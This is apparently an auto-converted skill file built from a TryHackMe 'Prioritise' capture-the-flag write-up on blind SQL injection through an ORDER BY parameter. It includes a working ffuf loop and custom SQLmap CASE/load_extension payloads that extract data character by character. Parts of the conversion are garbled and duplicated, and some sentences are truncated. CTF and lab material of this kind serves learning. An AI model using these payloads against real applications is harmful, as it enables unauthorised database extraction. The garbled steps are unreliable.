---
id: challenge-prioritise-3e478f
name: Prioritise
description: I figured out three ways of doing this: two with the same technique but with different tools, and one with SQLmap
category: web
triggers: [prioritise, sql_injection, tryhackme]
tools: [ffuf, burpsuite, sqlmap, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: chrispritchard-ctf-writeups-614698b23a2e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Prioritise

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `chrispritchard-ctf-writeups-614698b23a2e.json` (`TECH-A91DD2DE400F06E4`)
**Source validation:** `imported`

## When to use

- Prioritise
- sql_injection
- TryHackMe

## Steps

### 1. Solution 2: use FFUF from the attack box

If you dont have a corp willing to buy you $700NZD of burp suite professional, you can perform the same attack as solution 1 with ffuf. 1. you need a wordlist for the characters, like with burp. This can be created with the crunch tool: crunch 1 1 abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789 > wordlist 2. while ffuf supports multiple wordlists, getting this to work for me was a bit tricky, so instead I used a simple bash op: What this does is, for each number in 1 to 40, call f

```bash
for i in {1..40}; do ffuf -u "http://{target_ip}/?order=(CASE%20WHEN%20(SELECT%20hex(substr(flag,$i,1))%20FROM%20flag)%20=%20hex('FUZZ')%20THEN%20id%20ELSE%20load_extension(0)%20END)" -w wordlist -ignore-body 2>/dev/null >> result; done
```

### 2. Solution 3: SQLmap

To get SQLmap working, there are two things that need to be done: you need a custom payload that will trigger an 'error based blind', and you need it to not treat 500 errors as operational failures. 1. To ignore 500s, there is the simple parameter I somehow missed entirely until I came back to the room the following day, --ignore-code=500 2. To create the custom payload, I took a look at /usr/share/sqlmap/xml/payloads/, where the various payloads SQLmap uses are. What I wanted was a boolean base Documented artifact: Boolean-based blind - Parameter replace (CASE) 1 2 1 1,3 3 (CASE WHEN [INFERENCE] THEN [RANDNUM] ELSE NULL END) (CASE WHEN [RANDNUM]=[RANDNUM] THEN [RANDNUM] ELSE NULL END) (CASE WHEN [RANDNUM]=[RANDNUM1] THEN [RANDNUM] ELSE NULL END)

**Expected:** output of SQLmap (-v 5 will show you exactly what its running) 3.

### 3. Solution 3: SQLmap (command 2)

To get SQLmap working, there are two things that need to be done: you need a custom payload that will trigger an 'error based blind', and you need it to not treat 500 errors as operational failures. 1. To ignore 500s, there is the simple parameter I somehow missed entirely until I came back to the room the following day, --ignore-code=500 2. To create the custom payload, I took a look at /usr/share/sqlmap/xml/payloads/, where the various payloads SQLmap uses are. What I wanted was a boolean base Documented artifact: CUSTOM Boolean-based blind - Parameter replace (CASE) 1 2 1 1,3 3 (CASE WHEN [INFERENCE] THEN [RANDNUM] ELSE load_extension(0) END) (CASE WHEN [RANDNUM]=[RANDNUM] THEN [RANDNUM] ELSE load_extension(0) END) (CASE WHEN [RANDNUM]=[RANDNUM1] THEN [RANDNUM] ELSE load_extension(0) END)

**Expected:** output of SQLmap (-v 5 will show you exactly what its running) 3.

## Placeholders to review

`CASE`, `SELECT`, `FUZZ`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
